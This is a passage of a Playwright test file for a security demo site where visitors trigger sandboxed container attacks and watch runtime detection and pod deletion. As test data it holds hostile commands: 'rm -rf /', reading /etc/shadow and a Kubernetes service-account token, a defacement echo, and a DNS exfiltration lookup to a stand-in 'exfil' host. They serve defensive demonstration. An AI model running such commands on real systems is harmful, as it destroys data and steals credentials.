              return r.width > 0 && (r.left < -1 || r.right > document.documentElement.clientWidth + 1);
            })
            .map((e) => e.closest("section")?.id),
        );
      for (const width of [360, 320]) {
        await page.setViewportSize({ width, height: 780 });
        await page.goto("/?mock=1");
        if (wide) expect(await page.evaluate(() => getComputedStyle(document.body).fontFamily)).toContain("DejaVu Sans");
        await expect(page.locator("#correlation")).toBeVisible();
        const toggles = page.locator(".section__toggle");
        await expect(toggles).toHaveCount(6);
        expect(await past()).toEqual([]);
        await noHorizontalScroll(page);
        // The jump bar's four links fit in one row ("How it works" says "How" this narrow); with a wider
        // font it scrolls sideways inside itself, never the page (noHorizontalScroll above).
        if (!wide) await nothingPastEdge(page, ".site-header");
        for (const t of await toggles.all()) await t.click();
        expect(await past()).toEqual([]);
        await noHorizontalScroll(page);
      }
    });
  }
});

test.describe("mock mode", () => {
  test("the mock banner stays on screen when the page opens at #attack", async ({ page }) => {
    await page.goto("/?mock=1#attack");
    // Landed at #attack, below the sticky header's height (scroll-padding-top).
    await expect.poll(() => page.evaluate(() => scrollY)).toBeGreaterThan(400);
    await expect(page.locator("#mock-banner")).toBeInViewport();
    await page.mouse.wheel(0, 3000);
    await expect(page.locator("#mock-banner")).toBeInViewport();
  });

  test("posture, scenarios and history render from fixtures", async ({ page }) => {
    await openSections(page);
    const problems = guardConsole(page);
    await page.goto("/?mock=1");
    await expect(page.locator("#mock-banner")).toBeVisible();
    await expect(page.locator("#posture-panel .tile")).toHaveCount(4);
    await expect(page.getByRole("table", { name: /Kyverno policy reports/ })).toBeVisible();
    await expect(page.getByRole("table", { name: /Critical \+ high findings per image/ })).toBeVisible();
    await expect(page.locator(".posture-split")).toContainText("third-party images");
    await expect(page.locator(".scenario")).toHaveCount(4);
    await expect(page.locator("#timeline-conn")).toHaveAttribute("data-state", "open");
    await expect(page.locator(".run")).toHaveCount(1);
    await noHorizontalScroll(page);
    expect(problems).toEqual([]);
  });

  test("launching an attack streams attack -> detection -> response into the timeline", async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.5");
    const card = page.locator('.scenario[data-scenario="network-tool"]');
    // The guarded pod alone: one run, one pod, as the timeline below reads it.
    const button = card.getByRole("button", { name: "Guarded pod only" });
    await expect(button).toHaveAttribute("aria-disabled", "false");
    await button.click();

    await expect(page.locator("#launch-status")).toContainText("queued as run");
    // While the run is active every launch button is locked.
    await expect(page.locator('.scenario[data-scenario="shell-in-container"] .btn--attack')).toHaveAttribute("aria-disabled", "true");

    const run = page.locator(".run").first();
    await expect(run.locator(".run__title")).toHaveText("Download tool in a container");
    await expect(run.locator(".stage--detect")).toHaveAttribute("data-reached", "true");
    await expect(run.locator(".stage--detect .stage__delta")).toHaveText(/^\+\d/);
    await expect(run.locator(".stage--respond")).toHaveAttribute("data-reached", "true");
    await expect(run.locator(".chip--state")).toHaveText("Finished");
    await expect(page.locator("#timeline-live")).toContainText("finished");
    await expect(button).toHaveAttribute("aria-disabled", "false");

    await run.getByText("Raw events").click();
    await expect(run.locator(".run__events")).toContainText("kubernetes:label");
    expect(problems).toEqual([]);
  });

  test("a 429 locks the launcher with a countdown from Retry-After", async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.1&mock-limit=1");
    const button = page.locator('.scenario[data-scenario="shell-in-container"] .btn--attack');
    await button.click();
    await expect(page.locator(".run").first().locator(".chip--state")).toHaveText("Finished");
    await expect(button).toHaveAttribute("aria-disabled", "false");
    await button.click();
    await expect(button).toHaveAttribute("aria-disabled", "true");
    await expect(button).toContainText("Rate limited");
    // The copy names the limit /api/limits says is used up (the API's 429 says only "attack rate limit
    // reached"), and the countdown from Retry-After lives in the same line.
    await expect(page.locator("#launch-status")).toContainText("Your network address has no run left right now: 1 per 10 min");
    await expect(page.locator("#launch-status")).not.toContainText("a few attacks per 10 minutes");
    await expect(page.locator("#launch-status .launch-status__countdown")).toContainText(/Unlocks in \d+:\d\d/);
    expect(problems).toEqual([]);
  });
});

test.describe("live run console (mock)", () => {
  test("a full run lights the pipeline, runs the kill-timer, shows the pod and the victim", async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1");
    const consoleEl = page.locator("#console");
    // The run's in-between states last a few hundred milliseconds (the kill-timer runs for about half
    // a second), shorter than an assertion's polling can be sure to see. Every state the console
    // passes through is recorded as it happens instead, and the sequence is checked afterwards.
    await page.evaluate(() => {
      const root = document.getElementById("console") as HTMLElement;
      const seen: { victim: string; text: string; falcoLit: boolean; timer: string; who: string }[] = [];
      const record = () => {
        const s = {
          victim: root.querySelector(".browser")?.getAttribute("data-status") ?? "",
          text: root.querySelector(".browser")?.textContent ?? "",
          falcoLit: root.querySelector('.hop[data-hop="falco"]')?.getAttribute("data-state") === "lit",
          timer: root.querySelector(".killtimer")?.getAttribute("data-state") ?? "",
          who: root.querySelector(".console__who")?.textContent ?? "",
        };
        const last = seen[seen.length - 1];
        if (!last || JSON.stringify(last) !== JSON.stringify(s)) seen.push(s);
      };
      new MutationObserver(record).observe(root, { subtree: true, childList: true, attributes: true, characterData: true });
      (window as unknown as { consoleStates: typeof seen }).consoleStates = seen;
    });
    await page.locator('.scenario[data-scenario="shell-in-container"] .scenario__alt').click();
    // The run takes the console over (live for its whole length), then ends.
    await expect(consoleEl).toHaveAttribute("data-state", "live");
    await expect(consoleEl).toHaveAttribute("data-state", "done", { timeout: 15_000 });
    await expect(consoleEl.locator(".browser")).toHaveAttribute("data-status", "gone");
    await expect(consoleEl.locator(".hop[data-state=lit]")).toHaveCount(8, { timeout: 15_000 });
    await expect(consoleEl.locator(".killtimer")).toHaveAttribute("data-state", "stopped");
    const states = await page.evaluate(() => (window as unknown as { consoleStates: { victim: string; text: string; falcoLit: boolean; timer: string; who: string }[] }).consoleStates);
    // Only what the console showed once this run had taken it over (before, it showed the history).
    const own = states.slice(states.findIndex((s) => s.who === "Your run"));
    const changes = (xs: string[]) => xs.filter((x, i) => x !== "" && x !== xs[i - 1]);
    expect(states.some((s) => s.who === "Your run")).toBe(true);
    // Before its first answer the shop is "booting", with the pod's phase from the pod watch.
    expect(own.some((s) => /Shop booting · pod (Pending|ContainerCreating|Running)/.test(s.text))).toBe(true);
    // The shop is up first, then defaced by the pre_exec — while nothing is detected yet — then gone.
    expect(changes(own.map((s) => s.victim))).toEqual(["waiting", "fresh", "defaced", "gone"]);
    expect(own.some((s) => s.victim === "defaced" && !s.falcoLit)).toBe(true);
    // The kill-timer waits, runs from the detected syscall, and stops at the response.
    expect(changes(own.map((s) => s.timer))).toEqual(["idle", "running", "stopped"]);
    await expect(consoleEl.locator(".killtimer__value")).toHaveText(/^0\.\d{3}$/);
    // FIX 3: it played in real time; the badge states how fast that was, next to something human.
    await expect(consoleEl.locator(".replay-badge")).toContainText(/Real time · real: \d+ ms from the detected syscall to pod deleted · (faster|about as fast|quicker|in under|in a couple)/);
    // One number, two places: the badge's real duration is the kill-timer's reading.
    const badgeMs = Number(/real: (\d+) ms/.exec((await consoleEl.locator(".replay-badge").textContent()) ?? "")?.[1]);
    expect(Number(await consoleEl.locator(".killtimer__value").textContent()) * 1000).toBeCloseTo(badgeMs, 0);
    // The slow replay is offered, not forced; clicking it runs the dwelled playback.
    const replayBtn = consoleEl.getByRole("button", { name: "Replay slowly" });
    await expect(replayBtn).toBeVisible();
    await replayBtn.click();
    await expect(consoleEl.locator(".replay-badge")).toContainText(/Replay(ing|ed) at 1\/\d+ speed/);
    // Talon logs after the API server acted; its hop shows the API server's time as a bound.
    await expect(consoleEl.locator('.hop[data-hop="talon"] .hop__t')).toHaveText(/^≤ \+\d+ ms$/);
    await expect(consoleEl.locator('.hop[data-hop="talon"] .hop__what')).toHaveText("Talon deleted the pod");
    await expect(consoleEl.locator(".phase")).toHaveCount(5);
    await expect(consoleEl.locator(".card--pod")).toContainText(/sha256:[0-9a-f]{12}/);
    // Two steps: the pre_exec that defaced the shop without a terminal, then the detected shell.
    await expect(consoleEl.locator(".card--exec .steps > li")).toHaveCount(2);
    await expect(consoleEl.locator(".card--exec .steps > li").first()).toContainText("mv .index index.html &&");
    await expect(consoleEl.locator(".card--exec .steps > li").nth(1)).toContainText("Attack, in an interactive terminal");
    await expect(consoleEl.locator(".card--exec a").first()).toHaveAttribute("href", /^https:\/\/github\.com\/HubertMJ\/self-defending-portfolio\/blob\/[0-9a-f]{7,40}\//);
    await consoleEl.locator(".console__details > summary").click();
    await consoleEl.getByText("Verify it yourself").click();
    await expect(consoleEl.locator(".verify")).toContainText("cosign verify ghcr.io/hubertmj/self-defending-portfolio/scenario@sha256:");
    // The one identity every image is verified against (lib/provenance.ts, scripts/verify-image.sh; ADR 0035).
    await expect(consoleEl.locator(".verify")).toContainText(String.raw`--certificate-identity-regexp '^https://github\.com/HubertMJ/self-defending-portfolio/\.github/workflows/(build-images|build-web)\.yml@refs/heads/main$'`);
    await expect(consoleEl.locator(".utc tbody tr")).toHaveCount(8);
    await noHorizontalScroll(page);
    expect(problems).toEqual([]);
  });

  test("a quarantine shows the label, the cut network and the dropped packets", async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.5");
    await page.locator('.scenario[data-scenario="network-tool"] .scenario__alt').click();
    const consoleEl = page.locator("#console");
    await expect(consoleEl.locator(".browser")).toHaveAttribute("data-status", "unreachable");
    await expect(consoleEl.locator(".card--proof")).toContainText("sdp.hubertjablon.ski/quarantine: false → true");
    await expect(consoleEl.locator(".card--proof")).toContainText("Cilium dropped the probe");
    await expect(consoleEl.locator('.hop[data-hop="effect"] .hop__who')).toContainText("Cilium");
    await expect(consoleEl.locator('.hop[data-hop="effect"] .hop__what')).toHaveText("probe dropped");
    await expect(page.locator(".run").first().locator(".run__foot")).toContainText("including the time held in quarantine", { timeout: 15_000 });
    expect(problems).toEqual([]);
  });

  test("another visitor's run is shown read-only; missing details fail soft", async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-visitor=300&mock-details=0");
    const consoleEl = page.locator("#console");
    await expect(consoleEl.locator(".console__who")).toContainText("Someone else is attacking right now");
    await expect(consoleEl.locator(".browser__ro")).toHaveText("read-only");
    await expect(consoleEl.locator(".card--exec")).toContainText("does not publish scenario details");
    expect(problems).toEqual([]);
  });

  test("the history's Show button puts that run in the console", async ({ page }) => {
    await allActivity(page);
    await page.goto("/?mock=1&mock-speed=0.1");
    await page.locator('.scenario[data-scenario="sensitive-file-read"] .scenario__alt').click();
    await expect(page.locator(".run")).toHaveCount(2);
    await expect(page.locator(".run").first().locator(".chip--state")).toHaveText("Finished");
    await page.locator('.run[data-run="a7c3e9f1b2d40658"] .run__show').click();
    await expect(page.locator("#console .console__scenario")).toHaveText("Shell in a container");
    await expect(page.locator("#console-title")).toBeFocused();
    await page.getByRole("button", { name: "Back to the latest run" }).click();
    await expect(page.locator("#console .console__scenario")).toHaveText("Read /etc/shadow");
  });

  test("launching does not move the page: the status line links to the live run, and that link takes the visitor there", async ({ page }) => {
    await page.goto("/?mock=1");
    const button = page.locator('.scenario[data-scenario="drop-and-execute"] .btn--attack');
    // The press is the visitor's (Playwright scrolls the button into view to press it): scrollY is
    // read right after it, and must not change while the run starts and the console fills; nor may
    // the launcher's place in the document, which is what the browser's scroll anchoring would hide.
    const top = () => page.locator("#scenario-panel").evaluate((el) => Math.round(el.getBoundingClientRect().top + scrollY));
    await button.click();
    const before = await page.evaluate(() => scrollY);
    const t0 = await top();
    const link = page.locator("#launch-status a[href='#console']");
    await expect(link).toHaveText("live run below ↓");
    await expect(page.locator("#console .console__run")).toHaveCount(1);
    await page.waitForTimeout(300);
    expect(await top()).toBe(t0);
    expect(await page.evaluate(() => scrollY)).toBe(before);
    await link.click();
    await expect(page.locator("#console-title")).toBeInViewport();
    await noHorizontalScroll(page);
  });
});

test.describe("attacker's terminal (mock, ADR 0033)", () => {
  test("type, read real output, change the shop, reach an objective, then get killed", async ({ page }) => {
    await openSections(page);
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.3");
    const term = page.locator("#terminal");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    await expect(term.locator("#term-input")).toBeVisible();

    // An unknown line is answered locally and never sent anywhere.
    await term.locator("#term-input").fill("rm -rf /");
    await term.locator(".term__send").click();
    await expect(term.locator(".term__out")).toContainText("not in this sandbox's catalogue");

    // A real recon command streams real output back.
    await term.getByRole("button", { name: "id", exact: true }).click();
    await expect(term.locator(".term__out")).toContainText("uid=10001");
    // Each output line is its own bidi paragraph: a right-to-left run cannot reorder it.
    expect(await term.locator(".term__cmdout .term__line").first().evaluate((e) => getComputedStyle(e).unicodeBidi)).toBe("plaintext");

    // Defacing the shop changes the window beside the terminal; no rule fires.
    await term.getByRole("button", { name: /^echo pwned>/ }).click();
    await expect(term.locator(".term__shop .browser")).toHaveAttribute("data-status", "defaced");

    // Reading the flag reaches an objective.
    await term.getByRole("button", { name: "cat /srv/shop/.flag" }).click();
    await expect(term.locator(".term__out")).toContainText(/SDP\{[0-9a-f]{16}\}/);
    await expect(term.locator(".term__objhead")).toContainText(/Objectives · [1-9]/);

    // A detected command ends the session; the summary and the defence-map result appear.
    await term.getByRole("button", { name: "cat /etc/shadow" }).click();
    await expect(term.locator(".term__summary")).toBeVisible({ timeout: 15_000 });
    await expect(term.locator(".term__sumtitle")).toHaveText("Session over");
    // The summary shows the layers this session touched; all seven, lit, are in How it works (UX stage 1).
    await expect(term.locator(".term__summary .deflayer[data-state='detected']")).toHaveCount(1);
    await expect(term.locator(".term__summary a[href='#how']")).toHaveCount(1);
    await expect(page.locator("#defence-map .defmap__overlay")).toBeVisible();
    await expect(page.locator("#defence-map .deflayer")).toHaveCount(7);
    await expect(page.locator("#defence-map .deflayer[data-layer='runtime']")).toHaveAttribute("data-state", "detected");
    await expect(term.locator(".term__summary")).toContainText("Killed after your Enter");
    await expect(term.locator(".term__summary a", { hasText: "Open an issue" })).toHaveAttribute("href", /\/issues$/);
    await noHorizontalScroll(page);
    await nothingPastEdge(page, "#terminal");
    expect(problems).toEqual([]);
  });

  test("the session summary's layer map: each command's verdict badge in one column, 'ended the session' under it, nothing past the edge at 360 px", async ({ page }) => {
    await page.setViewportSize({ width: 360, height: 780 });
    await page.goto("/?mock=1&mock-speed=0.3");
    const term = page.locator("#terminal");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    for (const name of ["id", /^echo pwned>/, "cat /var/run/secrets/kubernetes.io/serviceaccount/token", "nslookup sdp-<flag>.x.exfil.sdp.test.", "cat /etc/shadow"]) {
      await term.getByRole("button", { name, exact: typeof name === "string" }).click();
      if (name !== "cat /etc/shadow") await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    }
    await expect(term.locator(".term__summary")).toBeVisible({ timeout: 15_000 });
    const lists = term.locator(".term__summary .deflayer__entries");
    expect(await lists.count()).toBeGreaterThanOrEqual(2);
    for (const list of await lists.all()) {
      const m = await list.evaluate((ul) => {
        const badges = [...ul.querySelectorAll<HTMLElement>(".deflayer__verdict, .deflayer__ended")].map((b) => b.getBoundingClientRect());
        const box = ul.getBoundingClientRect();
        const verdicts = [...ul.querySelectorAll<HTMLElement>(".deflayer__verdict")].map((b) => b.getBoundingClientRect());
        const rows = [...ul.children].map((li) => {
          const c = li.querySelector("code")!.getBoundingClientRect();
          const v = li.querySelector(".deflayer__verdict")!.getBoundingClientRect();
          return { codeTop: c.top, codeRight: c.right, verdictTop: v.top, verdictLeft: v.left };
        });
        return { rights: badges.map((b) => Math.round(b.right)), lefts: badges.map((b) => Math.round(b.left)), verdictLefts: verdicts.map((b) => Math.round(b.left)), right: box.right, rows };
      });
      expect(m.lefts.length).toBeGreaterThanOrEqual(m.rows.length);
      // One column: every badge shares one right edge, the verdicts one left edge.
      expect(new Set(m.rights).size).toBe(1);
      expect(new Set(m.verdictLefts).size).toBe(1);
      expect(m.rights[0]).toBeLessThanOrEqual(Math.round(m.right) + 1);
      for (const r of m.rows) {
        // A command never runs under its badge, however long it is; the badge sits on its first line.
        expect(r.codeRight).toBeLessThanOrEqual(r.verdictLeft + 1);
        expect(Math.abs(r.verdictTop - r.codeTop)).toBeLessThan(6);
      }
    }
    await expect(term.locator(".term__summary .deflayer__ended")).toHaveCount(1);
    await nothingPastEdge(page, ".term__summary");
    await noHorizontalScroll(page);
  });

  test("the bar counts down the 5-minute session and the 90 s idle limit without moving, and says why it ended", async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1");
    const term = page.locator("#terminal");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    const bar = term.locator(".term__bar");
    await expect(bar.locator(".term__clock")).toHaveAttribute("data-live", "true", { timeout: 10_000 });
    await expect(bar.locator(".term__left")).toHaveText(/^Session time: 4:5\d left$/);
    await expect(bar.locator(".term__idleleft")).toHaveText(/^Idle limit in idle 1:[23]\d$/);
    // A tick changes the numbers and nothing else: every item of the bar stays where it was.
    const boxes = () => bar.evaluate((b) => [...b.children].map((e) => JSON.stringify(e.getBoundingClientRect())));
    const before = { boxes: await boxes(), text: await bar.locator(".term__left").textContent() };
    await expect(bar.locator(".term__left")).not.toHaveText(before.text ?? "", { timeout: 2_500 });
    expect(await boxes()).toEqual(before.boxes);
    // The bar is dark in both themes; Leave reads on it in both.
    for (const scheme of ["light", "dark"] as const) {
      await page.emulateMedia({ colorScheme: scheme });
      const ratio = await bar.locator(".term__exit").evaluate((el) => {
        const lum = (c: string) => {
          const [r, g, b] = (c.match(/[\d.]+/g) ?? []).slice(0, 3).map(Number).map((x) => x / 255).map((x) => (x <= 0.03928 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4));
          return 0.2126 * r + 0.7152 * g + 0.0722 * b;
        };
        const [a, b] = [lum(getComputedStyle(el).color), lum(getComputedStyle(el.closest(".term__bar") as HTMLElement).backgroundColor)].sort((x, y) => y - x);
        return (a + 0.05) / (b + 0.05);
      });
      expect(ratio, scheme).toBeGreaterThanOrEqual(4.5);
    }
    await bar.getByRole("button", { name: "Leave" }).click();
    await expect(term.locator(".term__status")).toHaveText("session over — you left");
    await expect(term.locator(".term__sumlead")).toContainText("You left");
    await expect(bar.locator(".term__clock")).toBeHidden();
    expect(problems).toEqual([]);
  });

  test("a session left without a command ends at the idle limit, and the bar and the summary say so", async ({ page }) => {
    // At 0.03x the mock's 90 s idle limit is 2.7 s; the words come from the details, not the clock.
    await page.goto("/?mock=1&mock-speed=0.03");
    const term = page.locator("#terminal");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    await expect(term.locator(".term__status")).toHaveText("session over — ended after 90 s without a command", { timeout: 10_000 });
    await expect(term.locator(".term__sumlead")).toContainText("ended after 90 s without a command");
  });

  test("an unknown line is answered locally and never sent to the API", async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.3");
    const term = page.locator("#terminal");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 }); // enabled only once pod_ready
    await term.locator("#term-input").fill("sudo rm -rf /");
    await term.locator(".term__send").click();
    await expect(term.locator(".term__out")).toContainText("not in this sandbox's catalogue");
    // Nothing was sent: the mock answers in-page, so its own call log is the record of what was.
    const calls = await mockCalls(page);
    expect(calls).toContain("POST /api/attack/terminal"); // the log does record what is sent
    expect(calls.filter((c) => c.includes("/commands"))).toEqual([]);
    expect(problems).toEqual([]);
  });

  test("commands are offered only once the pod is ready", async ({ page }) => {
    await page.goto("/?mock=1&mock-speed=0.6");
    const term = page.locator("#terminal");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    // Before pod_ready the input is disabled and the status says starting.
    await expect(term.locator("#term-input")).toBeDisabled();
    await expect(term.locator(".term__status")).toContainText("starting the pod");
    await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
  });

  test("another visitor's terminal is read-only: no form, no chips, no POST", async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.4&mock-term-visitor=300");
    const term = page.locator("#terminal");
    await expect(term.locator(".term__status")).toContainText("read-only", { timeout: 10_000 });
    await expect(term.locator(".term__out")).toContainText("uid=10001", { timeout: 10_000 });
    await expect(term.locator("#term-input")).toBeHidden();
    await expect(term.locator(".term__chips")).toBeHidden();
    expect((await mockCalls(page)).filter((c) => !c.startsWith("GET "))).toEqual([]);
    expect(problems).toEqual([]);
  });

  test("falls back to the one-click demo when the API has no terminal catalogue", async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-details=0");
    const term = page.locator("#terminal");
    await expect(term.locator(".term-fallback")).toContainText("one-click attacks");
    // The one-click scenarios still work as the main attack path.
    await expect(page.locator(".scenario")).toHaveCount(4);
    expect(problems).toEqual([]);
  });
});

test.describe("defence map and live stats (mock, ADR 0033)", () => {
  test("the How-it-works section is a seven-layer map with live posture evidence", async ({ page }) => {
    await openSections(page);
    const problems = guardConsole(page);
    await page.goto("/?mock=1");
    await expect(page.locator("#defence-map .deflayer")).toHaveCount(7);
    await expect(page.locator('#defence-map .deflayer[data-layer="admission"]')).toContainText("admission checks passing");
    await expect(page.locator('#defence-map .deflayer[data-layer="runtime"]')).toContainText("Falco");
    expect(problems).toEqual([]);
  });

  test("the hero shows live counters; the objectives, with the never-reached ones, live in the attack fold", async ({ page }) => {
    await page.goto("/?mock=1");
    const hero = page.locator("#hero-stats");
    await expect(hero).toBeVisible();
    // Site redesign 2026-10-12: the hero carries one line of three figures; no tiles, no last run, no objectives.
    await expect(hero.locator(".herostats__num")).toHaveCount(3);
    await expect(hero.locator(".herostats__tile")).toHaveCount(0);
    await expect(hero).toContainText(/attacks since \d{1,2} [A-Z][a-z]{2}\b/);
    await expect(hero).toContainText("detected runs answered");
    await expect(hero).toContainText("last detection to response");
    await expect(hero).not.toContainText("last run");
    await expect(hero.locator(".herostats__obj")).toHaveCount(0);
    await expect(hero).not.toContainText(/got out|call-home/i);
    // The objectives moved to a fold in the attack section; it opens to the never-reached ones.
    const obj = page.locator("#objectives");
    await page.locator("#objectives-fold > summary").click();
    await expect(obj.locator('.herostats__obj[data-never="true"]').first()).toContainText("not reached yet");
    await expect(obj.locator("a", { hasText: "Open an issue" })).toHaveAttribute("href", /\/issues$/);
    await expect(obj).not.toContainText(/got out|call-home/i);
    // The never-reached count is readable in both themes: 4.5:1 against its row at least.
    for (const scheme of ["light", "dark"] as const) {
      await page.emulateMedia({ colorScheme: scheme });
      const ratio = await obj.locator('.herostats__obj[data-never="true"] .herostats__objcount').first().evaluate((el) => {
        const rgb = (c: string) => {
          const n = (c.match(/[\d.]+/g) ?? []).map(Number);
          return c.startsWith("color(") ? n.slice(0, 3).map((x) => x * 255) : n.slice(0, 3);
        };
        const lum = (c: number[]) => {
          const [r, g, b] = c.map((x) => x / 255).map((x) => (x <= 0.03928 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4));
          return 0.2126 * r + 0.7152 * g + 0.0722 * b;
        };
        let bg = el as HTMLElement;
        while (getComputedStyle(bg).backgroundColor === "rgba(0, 0, 0, 0)") bg = bg.parentElement as HTMLElement;
        const row = el.closest(".herostats__obj") as HTMLElement;
        const [a, b] = [lum(rgb(getComputedStyle(el).color)), lum(rgb(getComputedStyle(bg).backgroundColor))].sort((x, y) => y - x);
        return Number(getComputedStyle(row).opacity) * ((a + 0.05) / (b + 0.05));
      });
      expect(ratio, scheme).toBeGreaterThanOrEqual(4.5);
    }
  });
});

test.describe("unguarded twin (mock, ADR 0033)", () => {
  test("the card's main button runs with and without the response, side by side", async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.4");
    const card = page.locator('.scenario[data-scenario="network-tool"]');
    // The main button runs both pods; the card says so, and offers the guarded pod alone beside it.
    await expect(card.locator(".btn--attack")).toHaveText(/Launch side by side/);
    await expect(card.locator(".scenario__alt")).toHaveText("Guarded pod only");
    // The explainer is said once above the cards now (site redesign 2026-10-12), not on each card.
    await expect(page.locator(".launcher__note")).toContainText("an unguarded twin where Falco sees it and nothing answers");
    await card.locator(".btn--attack").click();
    const twin = page.locator("#console .twin");
    await expect(twin).toBeVisible({ timeout: 8_000 });
    const posts = await page.evaluate(() => (window as unknown as { sdpMock: { calls: string[] } }).sdpMock.calls.filter((c) => c.startsWith("POST ")));
    expect(posts).toEqual(["POST /api/attack/network-tool?compare=1"]);
    await expect(twin.locator(".twin__arm")).toHaveCount(2);
    // The guarded pod is cut off; the unguarded one stays compromised, with nothing answering.
    await expect(twin.locator(".twin__arm--guarded .browser")).toHaveAttribute("data-status", "unreachable", { timeout: 12_000 });
    await expect(twin.locator(".twin__arm--unguarded .browser")).toHaveAttribute("data-status", "compromised");
    await expect(twin).toContainText("nothing answered");
    await expect(twin).toContainText("attacker has held this pod");
    await noHorizontalScroll(page);
    expect(problems).toEqual([]);
  });
});

test.describe("the hero diagram stays inside the page (2026-10-14)", () => {
  for (const width of [1280, 1440, 1920, 2560]) {
    test(`at ${width} px, default and Technical Mode, every zone and node is inside the wrap's gutter and on screen`, { tag: "@default" }, async ({ page, isMobile }) => {
      test.skip(isMobile, "a desktop layout");
      await page.setViewportSize({ width, height: 1000 });
      await page.goto("/?mock=1");
      for (const tech of [false, true]) {
        if (tech) await page.locator("#tech-toggle").click();
        const r = await page.evaluate(() => {
          const wrap = document.getElementById("diagram") as HTMLElement;
          const cs = getComputedStyle(wrap);
          const w = wrap.getBoundingClientRect();
          const inner = { left: w.left + parseFloat(cs.paddingLeft), right: w.right - parseFloat(cs.paddingRight) };
          const parts = [...wrap.querySelectorAll(".dg-wide :is(.dg-zonebox, .dg-box, .dg-label, .dg-sub, .dg-zonetitle, .dg-zonesub)")].map((e) => e.getBoundingClientRect()).filter((b) => b.width > 0);
          return { inner, vw: innerWidth, left: Math.min(...parts.map((b) => b.left)), right: Math.max(...parts.map((b) => b.right)) };
        });
        expect(r.left, `tech ${tech}`).toBeGreaterThanOrEqual(r.inner.left - 1);
        expect(r.right, `tech ${tech}`).toBeLessThanOrEqual(r.inner.right + 1);
        expect(r.left).toBeGreaterThan(8);
        expect(r.right).toBeLessThan(r.vw - 8);
        // As drawn in this browser's fonts: every node's words clear of its frame (in the drawing's units).
        const gap = await page.evaluate(() =>
          Math.min(
            ...[...document.querySelectorAll(".dg-wide .dg-node")].flatMap((n) => {
              const box = (n.querySelector(".dg-box") as SVGGraphicsElement).getBBox();
              return [...n.querySelectorAll<SVGTextElement>(".dg-label, .dg-sub")].map((t) => {
                const b = t.getBBox();
                return Math.min(b.x - box.x, box.x + box.width - (b.x + b.width));
              });
            }),
          ),
        );
        expect(gap).toBeGreaterThanOrEqual(10);
      }
    });
  }

  test("on a phone, the vertical diagram is inside the screen with a margin", { tag: "@default" }, async ({ page, isMobile }) => {
    test.skip(!isMobile, "the phone layout");
    await page.goto("/?mock=1");
    const r = await page.evaluate(() => {
      const parts = [...document.querySelectorAll(".dg-narrow :is(.dg-box, .dg-label, .dg-sub)")].map((e) => e.getBoundingClientRect()).filter((b) => b.width > 0);
      return { vw: innerWidth, left: Math.min(...parts.map((b) => b.left)), right: Math.max(...parts.map((b) => b.right)) };
    });
    expect(r.left).toBeGreaterThan(8);
    expect(r.right).toBeLessThan(r.vw - 8);
    // As drawn in this browser's fonts: every node's words clear of its frame, the phone's diagram too.
    const gap = await page.evaluate(() =>
      Math.min(
        ...[...document.querySelectorAll(".dg-narrow .dg-node")].flatMap((n) => {
          const box = (n.querySelector(".dg-box") as SVGGraphicsElement).getBBox();
          return [...n.querySelectorAll<SVGTextElement>(".dg-label, .dg-sub")].map((t) => {
            const b = t.getBBox();
            return Math.min(b.x - box.x, box.x + box.width - (b.x + b.width));
          });
        }),
      ),
    );
    expect(gap).toBeGreaterThanOrEqual(6);
  });
});

test.describe("one left edge (2026-10-14)", () => {
  for (const width of [1440, 1920, 2560]) {
    test(`at ${width} px every section's heading, the hero and the footer start under the header's brand`, { tag: "@default" }, async ({ page, isMobile }) => {
      test.skip(isMobile, "a desktop layout");
      await page.setViewportSize({ width, height: 1000 });
      await page.goto("/?mock=1");
      const brand = await page.locator(".site-header .brand").evaluate((e) => e.getBoundingClientRect().left);
      const heads = await page.locator("main > .section .section__head > h2:visible").evaluateAll((els) => els.map((e) => [e.id, e.getBoundingClientRect().left] as const));
      expect(heads.length).toBeGreaterThanOrEqual(5);
      for (const [id, x] of heads) expect(Math.abs(x - brand), id).toBeLessThanOrEqual(1);
      const others = await page.locator("#hero-title, .site-footer__inner > :first-child").evaluateAll((els) => els.map((e) => e.getBoundingClientRect().left));
      for (const x of others) expect(Math.abs(x - brand)).toBeLessThanOrEqual(1);
      // Prose keeps a reading width.
      for (const w of await page.locator(".section__lead:visible").evaluateAll((els) => els.map((e) => e.getBoundingClientRect().width))) expect(w).toBeLessThan(900);
    });
  }
});

test.describe("the live run console reads at a glance (mock, 2026-10-14)", () => {
  test("Technical Mode: each pod a headline and its key steps one line each; the record, the explanations, the ids and the raw data behind Details", { tag: "@default" }, async ({ page }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.3");
    await page.locator("#tech-toggle").click();
    await page.locator('.scenario[data-scenario="shell-in-container"] .btn--attack').click();
    const c = page.locator("#console");
    const arms = c.locator(".armsum");
    await expect(arms).toHaveCount(2, { timeout: 8_000 });
    await expect(arms.first().locator(".armsum__badge")).toHaveText("guarded · sandbox");
    await expect(arms.nth(1).locator(".armsum__badge")).toHaveText("unguarded · sandbox-unguarded");
    await expect(arms.first().locator(".armsum__name")).toHaveText("Shell in a container");
